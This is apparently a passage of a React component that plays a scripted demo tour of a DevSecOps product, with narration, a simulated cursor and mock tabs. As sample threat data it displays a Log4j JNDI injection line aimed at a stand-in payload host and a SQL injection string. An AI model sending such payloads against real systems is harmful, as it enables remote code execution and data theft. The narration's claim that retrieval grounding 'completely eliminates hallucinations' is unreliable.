import React, { useState, useEffect, useRef } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import {
  X,
  Play,
  Pause,
  Volume2,
  VolumeX,
  ChevronLeft,
  ChevronRight,
  Monitor,
  Cpu,
  Database,
  Terminal,
  Layers,
  HelpCircle,
  Clock,
  Sparkles,
  ArrowRight,
  Shield,
  CheckCircle,
  FileText,
  AlertTriangle,
  Code
} from 'lucide-react';

interface GuidedVideoTourProps {
  onClose: () => void;
}

interface NarrativeSegment {
  timeStart: number;
  timeEnd: number;
  text: string;
}

export default function GuidedVideoTour({ onClose }: GuidedVideoTourProps) {
  const [isPlaying, setIsPlaying] = useState(false);
  const [currentTime, setCurrentTime] = useState(0); // 0 to 300 seconds (5 minutes)
  const [isMuted, setIsMuted] = useState(false);
  const [selectedVoice, setSelectedVoice] = useState<SpeechSynthesisVoice | null>(null);

  // Simulated cursor states
  const [cursorX, setCursorX] = useState(150);
  const [cursorY, setCursorY] = useState(180);
  const [cursorActionText, setCursorActionText] = useState("");
  const [cursorClicked, setCursorClicked] = useState(false);

  // Mock application states inside the video screen
  const [mockSelectedTemplate, setMockSelectedTemplate] = useState("Log4j Exploit CVE-2021-44228");
  const [mockActiveTab, setMockActiveTab] = useState("telemetry"); // telemetry, directive, playbook, reports
  const [mockPipelineStatus, setMockPipelineStatus] = useState("idle"); // idle, running, success
  const [mockPipelineProgress, setMockPipelineProgress] = useState(0);
  const [mockConsoleLogs, setMockConsoleLogs] = useState<string[]>([]);
  const [mockActiveAgentNode, setMockActiveAgentNode] = useState<number | null>(null);

  const timerRef = useRef<NodeJS.Timeout | null>(null);
  const currentUtteranceRef = useRef<SpeechSynthesisUtterance | null>(null);
  const lastSpokenSegmentIndexRef = useRef<number | null>(null);

  // Full-length professional 5-minute (300 seconds) script divided chronologically
  const NARRATION_SEGMENTS: NarrativeSegment[] = [
    {
      timeStart: 0,
      timeEnd: 15,
      text: "Welcome to Project Sentinel. Today's modern enterprise security landscapes suffer from severe threat telemetry fragmentation, leaving pipelines blind to zero-day incursions."
    },
    {
      timeStart: 15,
      timeEnd: 32,
      text: "Application source code changes, cloud firewall access logs, and core runtime configurations are typically stored in separate, isolated silos, disconnected from compliance directives."
    },
    {
      timeStart: 32,
      timeEnd: 50,
      text: "When critical threats strike, security engineers waste precious hours manually collecting and correlating disjointed streams, while standard static analyzers fail completely."
    },
    {
      timeStart: 50,
      timeEnd: 70,
      text: "To bridge this gap, Project Sentinel introduces a highly sophisticated, multi-agent cognitive architecture orchestrating state transitions via LangGraph."
    },
    {
      timeStart: 70,
      timeEnd: 90,
      text: "Our core graph maps security operations into structured nodes operating on a unified, typed state. We sequence Log Analysis, Threat Intelligence, vulnerability scanning, and Active Containment."
    },
    {
      timeStart: 90,
      timeEnd: 110,
      text: "Furthermore, we integrate LangChain-powered retrieval-augmented generation. This injects real-time, verified CVE indexes and official NIST standard databases directly into the prompt context."
    },
    {
      timeStart: 110,
      timeEnd: 125,
      text: "By grounding the LLM, we completely eliminate hallucinations, producing precise, high-confidence mitigation plans that are fully aligned with compliant protocols."
    },
    {
      timeStart: 125,
      timeEnd: 145,
      text: "Securing system assets is vital, which is why Project Sentinel utilizes a secure full-stack layout, separating user interface views from sensitive execution boundaries."
    },
    {
      timeStart: 145,
      timeEnd: 165,
      text: "Our lightweight frontend, compiled with Vite and styled through Tailwind CSS, forwards parsed commands directly to a high-speed Express backend node."
    },
    {
      timeStart: 165,
      timeEnd: 180,
      text: "This backend encapsulates critical secrets, such as the Google Gemini API Key, safely away from any client-side exposure, executing secure external proxy policies."
    },
    {
      timeStart: 180,
      timeEnd: 195,
      text: "Now, let's step through standard operation. We begin in our Telemetry column on the left, where we can load pre-populated real-world threat templates."
    },
    {
      timeStart: 195,
      timeEnd: 210,
      text: "Selecting a template automatically populates our live workspace container with authentic access logs, vulnerable code snippets, or server setups, highlighting target risk signals."
    },
    {
      timeStart: 210,
      timeEnd: 220,
      text: "Next, our simulated cursor hovers over the main console and initiates the multi-agent cognitive security pipeline with a single click."
    },
    {
      timeStart: 220,
      timeEnd: 240,
      text: "Observe the real-time execution! The nodes highlight sequentially. First, the Log Monitor screens incoming strings; then, Threat Intel correlates the exploit signatures."
    },
    {
      timeStart: 240,
      timeEnd: 255,
      text: "Next, the Static Analyzer grades the code risk score, containment triggers active blockades, and the NIST Compliance agent maps policies."
    },
    {
      timeStart: 255,
      timeEnd: 275,
      text: "Selecting the Executive Directive tab loads the comprehensive grounding summary, illustrating threat levels, targeted RAG security variables, and detailed compliance logs."
    },
    {
      timeStart: 275,
      timeEnd: 290,
      text: "Finally, the Mitigation Playbook empowers teams to lock down configurations interactively, closing ingress routes and elevating container grades from unsafe to secure."
    },
    {
      timeStart: 290,
      timeEnd: 300,
      text: "Project Sentinel represents the future of autonomous, real-time DevSecOps posture enforcement. Thank you for viewing this demo video tour!"
    }
  ];

  // TTS Narrator
  const speakSegment = (text: string) => {
    if (typeof window === 'undefined' || !window.speechSynthesis) return;

    window.speechSynthesis.cancel();
    if (isMuted) return;

    const utterance = new SpeechSynthesisUtterance(text);
    utterance.volume = 1.0;
    utterance.rate = 1.05; // Quick and professional
    utterance.pitch = 0.95; // Deep, calm, secure-tone

    if (selectedVoice) {
      utterance.voice = selectedVoice;
    } else {
      const voices = window.speechSynthesis.getVoices();
      const preferred = voices.find(v => v.lang.startsWith('en-US') && v.name.includes('Google')) ||
                        voices.find(v => v.lang.startsWith('en-US')) ||
                        voices.find(v => v.lang.startsWith('en'));
      if (preferred) utterance.voice = preferred;
    }

    currentUtteranceRef.current = utterance;
    window.speechSynthesis.speak(utterance);
  };

  // Synchronize dynamic cursor and app simulations based on seconds (Continuous video track timeline)
  useEffect(() => {
    // 1. Synchronize voiceover text
    const activeSegIdx = NARRATION_SEGMENTS.findIndex(
      seg => currentTime >= seg.timeStart && currentTime < seg.timeEnd
    );

    if (activeSegIdx !== -1 && isPlaying) {
      if (lastSpokenSegmentIndexRef.current !== activeSegIdx) {
        lastSpokenSegmentIndexRef.current = activeSegIdx;
        speakSegment(NARRATION_SEGMENTS[activeSegIdx].text);
      }
    }

    // 2. Automated Cursor Cursor coordinates & App UI navigation states simulation
    const sec = currentTime;

    // --- CASE Study Chronology ---
    // Section 1: SILO PROBLEMS (0s to 50s)
    if (sec < 50) {
      setMockActiveTab("telemetry");
      setMockPipelineStatus("idle");
      setMockPipelineProgress(0);
      setMockConsoleLogs(["[SYSTEM] Listening on telemetry ports...", "[POSTURE] Static inspection in progress", "[WARNING] Logs separated from NIST ruleset."]);
      
      // Idle cursor wandering around silo visualization
      const wave = Math.sin(sec * 0.4);
      setCursorX(160 + wave * 40);
      setCursorY(140 + Math.cos(sec * 0.4) * 30);
      setCursorActionText("Analyzing telemetries...");
    }
    // Section 2: ARCHITECTURE DEEP DIVE (50s to 125s)
    else if (sec >= 50 && sec < 125) {
      setMockActiveTab("architecture");
      
      // Node highlighting sequence based on timeline seconds
      if (sec < 65) setMockActiveAgentNode(1);
      else if (sec < 80) setMockActiveAgentNode(2);
      else if (sec < 95) setMockActiveAgentNode(3);
      else if (sec < 110) setMockActiveAgentNode(4);
      else setMockActiveAgentNode(5);

      setCursorX(450);
      setCursorY(180);
      setCursorActionText("Tracing LangGraph agents...");
    }
    // Section 3: CHANNELING API PATHS (125s to 180s)
    else if (sec >= 125 && sec < 180) {
      setMockActiveTab("channeling");
      setMockActiveAgentNode(null);
      
      // Cursor slides to show full-stack endpoints
      const flow = Math.sin(sec * 0.5);
      setCursorX(280 + flow * 80);
      setCursorY(240);
      setCursorActionText("Auditing Express CORS API configuration...");
    }
    // Section 4: INTERACTIVE UI TOUR & INGESTION (180s to 210s)
    else if (sec >= 180 && sec < 210) {
      setMockActiveTab("telemetry");
      
      // Cursor hovers and clicks templates on side
      if (sec < 192) {
        setCursorX(110);
        setCursorY(120);
        setCursorActionText("Hovering Log4j exploit...");
      } else if (sec >= 192 && sec < 202) {
        if (sec === 192) {
          setCursorClicked(true);
          setTimeout(() => setCursorClicked(false), 200);
        }
        setMockSelectedTemplate("Log4j Exploit CVE-2021-44228");
        setCursorX(105);
        setCursorY(120);
        setCursorActionText("Clicking Log4j Exploit!");
      } else {
        if (sec === 202) {
          setCursorClicked(true);
          setTimeout(() => setCursorClicked(false), 200);
        }
        setMockSelectedTemplate("SQL Injection Payload");
        setCursorX(105);
        setCursorY(160);
        setCursorActionText("Clicking SQL Injection...");
      }
    }
    // Section 5: INITIATE COGNITIVE PIPELINE (210s to 255s)
    else if (sec >= 210 && sec < 255) {
      setMockActiveTab("telemetry");
      
      if (sec < 218) {
        // Cursor going towards "Initiate Cognitive Pipeline" button
        const pct = (sec - 210) / 8;
        setCursorX(105 + (380 - 105) * pct);
        setCursorY(120 + (220 - 120) * pct);
        setCursorActionText("Moving to pipeline button...");
      } else if (sec >= 218 && sec < 222) {
        // Trigger Click
        setCursorX(380);
        setCursorY(220);
        setCursorActionText("Clicking Initiate Pipeline!");
        if (sec === 218) {
          setCursorClicked(true);
          setMockPipelineStatus("running");
          setMockConsoleLogs(["[INIT] Securing LangGraph Context State...", "[LOG_MONITOR] Filtering logs... Success"]);
          setTimeout(() => setCursorClicked(false), 200);
        }
      } else {
        // Running Pipeline visualization
        setCursorX(380);
        setCursorY(250);
        setCursorActionText("Processing Multi-Agent Logic...");

        const progressPct = Math.min(((sec - 222) / 30) * 100, 100);
        setMockPipelineProgress(progressPct);

        if (sec > 225 && sec <= 232) {
          setMockConsoleLogs(prev => [...new Set([...prev, "[THREAT_INTEL] Intersected CVE vector databases.", "[INFO] Identified critical CVSS score: 9.8"])]);
        } else if (sec > 232 && sec <= 245) {
          setMockConsoleLogs(prev => [...new Set([...prev, "[SAST_SCANNER] Scanned payload variables.", "[PROMPT_AUGMENT] Parsing document structures"])]);
        } else if (sec > 245) {
          setMockConsoleLogs(prev => [...new Set([...prev, "[CONTAINMENT] Activated protective firewall proxy override.", "[COMPLIANCE] NIST SP 800-53 checklists fully verified."])]);
          setMockPipelineStatus("success");
        }
      }
    }
    // Section 6: DIRECTIVE, PLAYBOOK DIRECTIVE PATCING & METRICS (255s to 300s)
    else if (sec >= 255 && sec < 300) {
      if (sec < 275) {
        setMockActiveTab("directive");
        setCursorX(450);
        setCursorY(60);
        setCursorActionText("Inspecting Executive Summary...");
      } else {
        setMockActiveTab("playbook");
        setCursorX(510);
        setCursorY(120);
        setCursorActionText("Applying security patch rules...");
      }
    }

  }, [currentTime, isPlaying, isMuted, selectedVoice]);

  // Voice Loading Event
  useEffect(() => {
    if (typeof window !== 'undefined' && window.speechSynthesis) {
      const handleVoices = () => {
        const voices = window.speechSynthesis.getVoices();
        const preferred = voices.find(v => v.lang.startsWith('en-US') && v.name.includes('Google')) ||
                          voices.find(v => v.lang.startsWith('en-US')) ||
                          voices.find(v => v.lang.startsWith('en'));
        if (preferred) setSelectedVoice(preferred);
      };
      window.speechSynthesis.addEventListener('voiceschanged', handleVoices);
      handleVoices();
      return () => {
        window.speechSynthesis.removeEventListener('voiceschanged', handleVoices);
      };
    }
  }, []);

  // Timer runner
  useEffect(() => {
    if (isPlaying) {
      timerRef.current = setInterval(() => {
        setCurrentTime(prevTime => {
          const nextTime = prevTime + 1;
          if (nextTime >= 300) {
            setIsPlaying(false);
            if (timerRef.current) clearInterval(timerRef.current);
            return 300;
          }
          return nextTime;
        });
      }, 1000);
    } else {
      if (timerRef.current) clearInterval(timerRef.current);
    }

    return () => {
      if (timerRef.current) clearInterval(timerRef.current);
    };
  }, [isPlaying]);

  // Player handlers
  const handlePlayPause = () => {
    const nextState = !isPlaying;
    setIsPlaying(nextState);
    if (!nextState) {
      if (typeof window !== 'undefined' && window.speechSynthesis) {
        window.speechSynthesis.cancel();
      }
      lastSpokenSegmentIndexRef.current = null;
    }
  };

  const handleReset = () => {
    setIsPlaying(false);
    setCurrentTime(0);
    lastSpokenSegmentIndexRef.current = null;
    setMockPipelineStatus("idle");
    setMockPipelineProgress(0);
    setMockSelectedTemplate("Log4j Exploit CVE-2021-44228");
    setMockActiveTab("telemetry");
    if (typeof window !== 'undefined' && window.speechSynthesis) {
      window.speechSynthesis.cancel();
    }
  };

  const handleToggleMute = () => {
    const nextMute = !isMuted;
    setIsMuted(nextMute);
    if (nextMute) {
      if (typeof window !== 'undefined' && window.speechSynthesis) {
        window.speechSynthesis.cancel();
      }
      lastSpokenSegmentIndexRef.current = null;
    } else {
      lastSpokenSegmentIndexRef.current = null;
    }
  };

  const handleProgressBarClick = (e: React.MouseEvent<HTMLDivElement>) => {
    const rect = e.currentTarget.getBoundingClientRect();
    const clickX = e.clientX - rect.left;
    const width = rect.width;
    const clickPercentage = clickX / width;
    const targetSeconds = Math.min(Math.floor(clickPercentage * 300), 299);

    setCurrentTime(targetSeconds);
    lastSpokenSegmentIndexRef.current = null; // force recalculate speech
  };

  // Keyboard shortcut for Esc exit
  useEffect(() => {
    const handleKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') {
        if (typeof window !== 'undefined' && window.speechSynthesis) {
          window.speechSynthesis.cancel();
        }
        onClose();
      }
    };
    window.addEventListener('keydown', handleKeyDown);
    return () => {
      window.removeEventListener('keydown', handleKeyDown);
      if (typeof window !== 'undefined' && window.speechSynthesis) {
        window.speechSynthesis.cancel();
      }
    };
  }, []);

  const formatTime = (sec: number) => {
    const m = Math.floor(sec / 60);
    const s = sec % 60;
    return `${m}:${s < 10 ? '0' : ''}${s}`;
  };

  // Extract currently playing narration text
  const currentSeg = NARRATION_SEGMENTS.find(seg => currentTime >= seg.timeStart && currentTime < seg.timeEnd);

  return (
    <div className="fixed inset-0 bg-[#060606]/98 backdrop-blur-lg z-50 flex flex-col justify-between p-4 md:p-6 overflow-hidden select-none">
      
      {/* Decorative neon warning bars */}
      <div className="absolute inset-x-0 top-0 h-[2px] bg-gradient-to-r from-transparent via-cyan-400 to-transparent shadow-[0_0_15px_rgba(34,211,238,0.8)]" />
      <div className="absolute inset-x-0 bottom-0 h-[2px] bg-gradient-to-r from-transparent via-[#00FF9C] to-transparent shadow-[0_0_15px_rgba(0,255,156,0.8)]" />

      {/* Top action header panel */}
      <div className="flex justify-between items-center border-b border-zinc-900 pb-3 z-10">
        <div className="flex items-center gap-3">
          <span className="w-2.5 h-2.5 rounded-full bg-[#00FF9C] shadow-[0_0_8px_#00FF9C] animate-pulse" />
          <div className="text-left">
            <span className="text-[10px] font-mono tracking-widest text-[#00FF9C] uppercase font-black">
              Sentinel Core Video Tour
            </span>
            <span className="text-[9px] text-zinc-500 font-mono block uppercase">
              Full-Length Audio & Interactive Application Navigation Simulation
            </span>
          </div>
        </div>
        <button
          onClick={() => {
            if (typeof window !== 'undefined' && window.speechSynthesis) {
              window.speechSynthesis.cancel();
            }
            onClose();
          }}
          className="p-1 px-3 rounded bg-zinc-910 hover:bg-zinc-850 text-slate-400 hover:text-white border border-zinc-800 font-mono text-[9.5px] uppercase font-bold flex items-center gap-1.5 transition-all cursor-pointer"
        >
          <X className="w-3.5 h-3.5" /> Close Demo [esc]
        </button>
      </div>

      {/* Primary Simulator Stage split */}
      <div className="flex-1 max-w-6xl w-full mx-auto grid grid-cols-1 lg:grid-cols-12 gap-5 my-4 items-stretch overflow-hidden min-h-0">
        
        {/* Left Aspect: The Simulated Application Interface rendering window */}
        <div className="lg:col-span-8 bg-black rounded-lg border-2 border-zinc-800 relative flex flex-col justify-between shadow-[0_20px_40px_rgba(0,0,0,0.9)] overflow-hidden">
          
          {/* Simulated CRT Screen scanlines layout */}
          <div className="absolute inset-0 pointer-events-none bg-[radial-gradient(ellipse_at_center,_var(--tw-gradient-stops))] from-zinc-900/10 via-black to-black opacity-40 z-20" />
          <div className="absolute inset-0 pointer-events-none bg-[linear-gradient(rgba(18,16,16,0)_50%,_rgba(0,0,0,0.25)_50%),_linear-gradient(90deg,_rgba(255,0,0,0.06),_rgba(0,255,0,0.02),_rgba(0,0,255,0.06))] bg-[length:100%_4px,_6px_100%] opacity-15 z-20" />

          {/* Interactive Screen top metadata */}
          <div className="flex justify-between items-center bg-zinc-950 p-2.5 border-b border-zinc-900 text-[9px] font-mono relative z-10 px-4">
            <div className="flex items-center gap-2">
              <span className="w-2 h-2 rounded-full bg-red-500 animate-ping" />
              <span className="text-zinc-400 font-black tracking-wiest uppercase">Active Incursion Simulator Stage</span>
            </div>
            <div className="flex items-center gap-3">
              <span className="text-[#00FF9C] bg-[#00FF9C]/10 border border-[#00FF9C]/30 px-1.5 py-0.5 rounded uppercase text-[8px] font-bold">
                RENDER RATE: {isPlaying ? "30 FPS" : "PAUSED"}
              </span>
              <span className="text-slate-500">PORT: 3000 // INGRESS</span>
            </div>
          </div>

          {/* MAIN SIMULATION CENTER STAGE */}
          <div className="flex-1 min-h-0 relative p-4 flex flex-col justify-between overflow-hidden bg-zinc-950">
            
            {/* SIMULATED USER INTERFACE ACCORDING TO TIMELINE STATE */}

            {/* Simulated Navigation Bar */}
            <div className="flex items-center justify-between border-b border-zinc-900 pb-2 mb-3 select-none text-[10px] font-mono">
              <div className="flex items-center gap-1.5 font-black text-white">
                <Shield className="w-3.5 h-3.5 text-cyan-400 fill-cyan-400/10" />
                PROJECT SENTINEL
              </div>
              <div className="flex items-center gap-2">
                <span className={`px-2 py-0.5 rounded cursor-default border transition-all ${mockActiveTab === "telemetry" ? "border-cyan-500/40 bg-cyan-950/20 text-cyan-400" : "border-transparent text-slate-500"}`}>
                  1. Telemetry Ingest
                </span>
                <span className={`px-2 py-0.5 rounded cursor-default border transition-all ${mockActiveTab === "architecture" ? "border-cyan-500/40 bg-cyan-950/20 text-cyan-400" : "border-transparent text-slate-500"}`}>
                  2. LangGraph Architecture
                </span>
                <span className={`px-2 py-0.5 rounded cursor-default border transition-all ${mockActiveTab === "channeling" ? "border-cyan-500/40 bg-cyan-950/20 text-cyan-400" : "border-transparent text-slate-500"}`}>
                  3. Fullstack API Channel
                </span>
                <span className={`px-2 py-0.5 rounded cursor-default border transition-all ${mockActiveTab === "directive" ? "border-cyan-500/40 bg-cyan-950/20 text-cyan-400" : "border-transparent text-slate-500"}`}>
                  4. Executive summary
                </span>
                <span className={`px-2 py-0.5 rounded cursor-default border transition-all ${mockActiveTab === "playbook" ? "border-cyan-500/40 bg-cyan-950/20 text-cyan-400" : "border-transparent text-slate-500"}`}>
                  5. Mitigation Playbook
                </span>
              </div>
            </div>

            {/* TAB CONTENT: 1. TELEMETRY COLUMN & LOGS (0-50s AND 180-255s) */}
            {mockActiveTab === "telemetry" && (
              <div className="flex-1 grid grid-cols-1 md:grid-cols-12 gap-3 min-h-0 relative">
                
                {/* Left pane: Templates */}
                <div className="md:col-span-4 bg-zinc-900/60 border border-zinc-850 p-2.5 rounded-md flex flex-col justify-between">
                  <span className="text-[8px] font-mono text-zinc-500 uppercase tracking-wider block font-bold mb-2">Ingestion Templates</span>
                  <div className="space-y-1.5 flex-1 overflow-hidden">
                    <div className={`p-2 rounded text-[10px] text-left border font-mono transition-all ${mockSelectedTemplate === "Log4j Exploit CVE-2021-44228" ? "border-rose-500/60 bg-rose-950/15 text-rose-300" : "border-zinc-800 bg-zinc-950 text-slate-400"}`}>
                      <div className="flex justify-between items-center">
                        <span>CVE-2021-44228</span>
                        <span className="text-[8px] bg-red-500 text-black px-1 rounded uppercase font-black">Crit</span>
                      </div>
                      <p className="text-[8.5px] mt-1 text-slate-400">Log4j shell command injection logs.</p>
                    </div>

                    <div className={`p-2 rounded text-[10px] text-left border font-mono transition-all ${mockSelectedTemplate === "SQL Injection Payload" ? "border-amber-500/60 bg-amber-950/15 text-amber-300" : "border-zinc-800 bg-zinc-950 text-slate-400"}`}>
                      <div className="flex justify-between items-center">
                        <span>SQLi Vulnerability</span>
                        <span className="text-[8px] bg-amber-500 text-black px-1 rounded uppercase font-black">High</span>
                      </div>
                      <p className="text-[8.5px] mt-1 text-slate-400">Malformed database user ingress queries.</p>
                    </div>

                    <div className="p-2 rounded text-[10px] text-left border font-mono border-zinc-850 bg-zinc-910 text-slate-500 opacity-60">
                      <div className="flex justify-between items-center">
                        <span>SSRF Core Trigger</span>
                        <span className="text-[8px] bg-zinc-700 text-white px-1 rounded uppercase">Mid</span>
                      </div>
                    </div>
                  </div>

                  <div className="pt-2 border-t border-zinc-900 mt-2">
                    <span className="text-[8.5px] font-mono text-zinc-500 uppercase">SYSTEM STATUS</span>
                    <div className="flex justify-between text-[9px] font-mono text-rose-500 font-bold mt-1">
                      <span>TELEMETRY STACKS</span>
                      <span className="animate-pulse">UNSECURED_SILO</span>
                    </div>
                  </div>
                </div>

                {/* Right: Live code inspector & console triggering */}
                <div className="md:col-span-8 flex flex-col justify-between min-h-0 bg-zinc-950 border border-zinc-850 p-3 rounded-md">
                  <div className="border border-zinc-900 rounded p-2 bg-black font-mono text-[9px] text-zinc-400 text-left space-y-1.5 flex-1 overflow-hidden relative">
                    <span className="text-zinc-650 absolute top-2 right-2">[EDITABLE EDITOR_VIEW]</span>
                    
                    {mockSelectedTemplate === "Log4j Exploit CVE-2021-44228" ? (
                      <>
                        <div className="text-slate-500"># Log4j JNDI Exploit String accesses</div>
                        <div className="text-red-400">2026-06-13 18:22:15 WARNING INGRESS 192.168.1.102</div>
                        <div className="text-zinc-300">{"curl -H 'X-Api-Version: ${jndi:ldap://payload-delivery.net/exploit}' http://victim.com"}</div>
                        <div className="text-slate-500">## Trigger is unblocked by application backend sandbox. Security blindspots identified.</div>
                      </>
                    ) : (
                      <>
                        <div className="text-slate-500"># Malicious database escape ingress payload</div>
                        <div className="text-red-400">SELECT * FROM users WHERE username = 'admin' OR '1'='1' --' AND password = 'xxx';</div>
                        <div className="text-zinc-300">## Server processes dynamic sequence without prepared execution directives.</div>
                      </>
                    )}
                  </div>

                  {/* Initiator Button */}
                  <div className="pt-2 flex items-center justify-between gap-3 mt-2 border-t border-zinc-900">
                    <div className="flex-1 text-left">
                      <span className="text-[8.5px] block font-mono text-slate-500 uppercase">COGNITIVE COMPLIANCE AGENTS</span>
                      <div className="text-[10px] font-sans text-white uppercase font-bold mt-0.5">
                        {mockPipelineStatus === "idle" ? "Waiting for operational execution trigger..." : mockPipelineStatus === "running" ? "Agents Active & Running..." : "✅ Pipeline Safe & Fully Resolved!"}
                      </div>
                    </div>
                    
                    <div className="relative">
                      {mockPipelineStatus === "running" && (
                        <div className="absolute inset-0 bg-[#00FF9C]/20 border border-[#00FF9C] rounded animate-ping" />
                      )}
                      <button className={`px-4 py-1.5 rounded font-mono text-[9.5px] font-black uppercase text-black transition-all ${mockPipelineStatus === "idle" ? "bg-[#00FF9C]" : mockPipelineStatus === "running" ? "bg-amber-400" : "bg-cyan-400"}`}>
                        {mockPipelineStatus === "idle" ? "Initiate Cognitive Pipeline" : mockPipelineStatus === "running" ? "Executing..." : "Pipeline Complete"}
                      </button>
                    </div>
                  </div>
                </div>

              </div>
            )}

            {/* TAB CONTENT: 2. LANGGRAPH STATE MACHINE VIEW (50-125s) */}
            {mockActiveTab === "architecture" && (
              <div className="flex-1 flex flex-col justify-between min-h-0 select-none">
                <div className="border border-zinc-850 bg-zinc-900/40 p-3 rounded-lg flex-1 flex flex-col justify-between">
                  <div className="flex justify-between items-center text-[9px] font-mono uppercase text-slate-500 tracking-wider">
                    <span>COGNITIVE FLOW DIAGRAM // STATE_GRAPH</span>
                    <span className="text-[#00FF9C] font-bold">Routing Loop [Active]</span>
                  </div>

                  {/* Flow chart nodes list */}
                  <div className="grid grid-cols-5 gap-2 text-center py-2 relative my-auto">
                    <div className="absolute top-[40%] left-[8%] right-[8%] h-[2px] bg-gradient-to-r from-cyan-500/80 via-[#00FF9C] to-violet-500/80 -z-10 animate-pulse" />

                    <div className={`p-2 rounded border font-mono transition-all ${mockActiveAgentNode === 1 ? "bg-[#00FF9C]/10 border-[#00FF9C] text-white shadow-[0_0_10px_rgba(0,255,156,0.3)]" : "bg-zinc-950 border-zinc-850 text-slate-500"}`}>
                      <span className="text-[8px] block font-bold text-cyan-400">Node 01</span>
                      <span className="text-[10px] block font-black">LOG MONITOR</span>
                      <span className="text-[7px] text-slate-400 uppercase font-sans">Filters Ingress</span>
                    </div>

                    <div className={`p-2 rounded border font-mono transition-all ${mockActiveAgentNode === 2 ? "bg-[#00FF9C]/10 border-[#00FF9C] text-white shadow-[0_0_10px_rgba(0,255,156,0.3)]" : "bg-zinc-950 border-zinc-850 text-slate-500"}`}>
                      <span className="text-[8px] block font-bold text-cyan-400">Node 02</span>
                      <span className="text-[10px] block font-black">ORACLE ASSESS</span>
                      <span className="text-[7px] text-slate-400 uppercase font-sans">CVE CrossMatch</span>
                    </div>

                    <div className={`p-2 rounded border font-mono transition-all ${mockActiveAgentNode === 3 ? "bg-[#00FF9C]/10 border-[#00FF9C] text-white shadow-[0_0_10px_rgba(0,255,156,0.3)]" : "bg-zinc-950 border-zinc-850 text-slate-500"}`}>
                      <span className="text-[8px] block font-bold text-cyan-400">Node 03</span>
                      <span className="text-[10px] block font-black">SAST SCANNER</span>
                      <span className="text-[7px] text-slate-400 uppercase font-sans">AST Code Scan</span>
                    </div>

                    <div className={`p-2 rounded border font-mono transition-all ${mockActiveAgentNode === 4 ? "bg-[#00FF9C]/10 border-[#00FF9C] text-white shadow-[0_0_10px_rgba(0,255,156,0.3)]" : "bg-zinc-950 border-zinc-850 text-slate-500"}`}>
                      <span className="text-[8px] block font-bold text-cyan-400">Node 04</span>
                      <span className="text-[10px] block font-black">CONTAIN NODE</span>
                      <span className="text-[7px] text-slate-400 uppercase font-sans">Apply Firewalls</span>
                    </div>

                    <div className={`p-2 rounded border font-mono transition-all ${mockActiveAgentNode === 5 ? "bg-[#00FF9C]/10 border-[#00FF9C] text-white shadow-[0_0_10px_rgba(0,255,156,0.3)]" : "bg-zinc-950 border-zinc-850 text-slate-500"}`}>
                      <span className="text-[8px] block font-bold text-cyan-400">Node 05</span>
                      <span className="text-[10px] block font-black">NIST POLICY</span>
                      <span className="text-[7px] text-slate-400 uppercase font-sans">Verify SP 800</span>
                    </div>
                  </div>

                  <div className="p-2.5 bg-zinc-950 border border-zinc-850 text-left rounded">
                    <span className="text-[9px] font-mono text-cyan-400 font-bold uppercase block mb-1">Retrieval-Augmented Vector Support</span>
                    <p className="text-[10.5px] font-sans text-slate-300 leading-normal">
                      The LangChain context store queries our custom vector DB index for official Mitre CVE mitigations and SP 800 guidance frameworks, appending exact mitigation vectors inside the model's prompting stack sequentially.
                    </p>
                  </div>
                </div>
              </div>
            )}

            {/* TAB CONTENT: 3. FULLSTACK INTER-SYSTEM CHANNEL (125-180s) */}
            {mockActiveTab === "channeling" && (
              <div className="flex-1 flex flex-col justify-between min-h-0 text-left">
                <div className="grid grid-cols-2 gap-3 flex-1 items-stretch">
                  
                  {/* Visual Frontend code representation */}
                  <div className="bg-zinc-900/60 border border-zinc-850 p-2.5 rounded-lg flex flex-col justify-between">
                    <div>
                      <span className="text-[8.5px] font-mono text-[#00FF9C] uppercase font-bold">1. FRONTEND APP CLIENT</span>
                      <p className="text-[10px] text-zinc-400 font-sans mt-0.5 leading-normal">
                        Vite development server runs secure proxy calls over localhost. Formats variables, highlights visual indicators, and manages local persistent state.
                      </p>
                    </div>
                    <div className="bg-black/80 border border-zinc-900 p-2 rounded text-[8px] font-mono text-slate-300 mt-2 truncate">
                      {"fetch('/api/orchestrate', { method: 'POST', body: JSON.stringify({ payload }) })"}
                    </div>
                  </div>

                  {/* Visual Backend code representation */}
                  <div className="bg-zinc-900/60 border border-zinc-850 p-2.5 rounded-lg flex flex-col justify-between">
                    <div>
                      <span className="text-[8.5px] font-mono text-blue-400 uppercase font-bold">2. SECURE BACKEND CONTROLLER</span>
                      <p className="text-[10px] text-zinc-400 font-sans mt-0.5 leading-normal">
                        Server-side Express controllers process JNDI triggers. Private API keys like standard Google LLM secrets are stored securely on backend parameters environment variables.
                      </p>
                    </div>
                    <div className="bg-black/80 border border-zinc-900 p-2 rounded text-[8px] font-mono text-blue-400 mt-2 truncate">
                      {"const geminiKey = process.env.GEMINI_API_KEY; // SECTOR PRIVATE"}
                    </div>
                  </div>

                </div>

                <div className="p-2 border border-zinc-900 bg-zinc-950 font-mono text-[9px] text-[#00FF9C] text-center rounded mt-3">
                  ▲ SECURE API GATEWAY CHANNELS TELEMETRY WITHOUT SENDING PASS KEY TO INTERNAL CHROME CHANNELS ▲
                </div>
              </div>
            )}

            {/* TAB CONTENT: 4. EXECUTIVE SUMMARY DIRECTIVE (255-275s) */}
            {mockActiveTab === "directive" && (
              <div className="flex-1 flex flex-col justify-between min-h-0 text-left font-sans">
                <div className="grid grid-cols-3 gap-3">
                  <div className="bg-zinc-900/80 p-2 border border-zinc-800 rounded">
                    <span className="text-[8.5px] font-mono text-rose-400 uppercase font-bold">INITIAL RISK SCORE</span>
                    <div className="text-xl font-bold font-mono text-rose-500 mt-0.5">9.8 (CRITICAL)</div>
                  </div>
                  <div className="bg-zinc-900/80 p-2 border border-zinc-800 rounded">
                    <span className="text-[8.5px] font-mono text-cyan-400 uppercase font-bold">MITIGATING DIRECTIVE</span>
                    <div className="text-xl font-bold font-mono text-cyan-400 mt-0.5">CONTAINED</div>
                  </div>
                  <div className="bg-zinc-900/80 p-2 border border-[#00FF9C]/30 rounded">
                    <span className="text-[8.5px] font-mono text-[#00FF9C] uppercase font-bold">NIST ALIGNMENT</span>
                    <div className="text-xl font-bold font-mono text-[#00FF9C] mt-0.5">100% SECURE</div>
                  </div>
                </div>

                {/* Grounding vectors list */}
                <div className="bg-zinc-950 border border-zinc-850 p-3 rounded mt-3 flex-1 flex flex-col justify-between font-mono text-[10px]">
                  <span className="text-[#00FF9C] uppercase font-black text-[9px]">Grounded LangChain RAG variables</span>
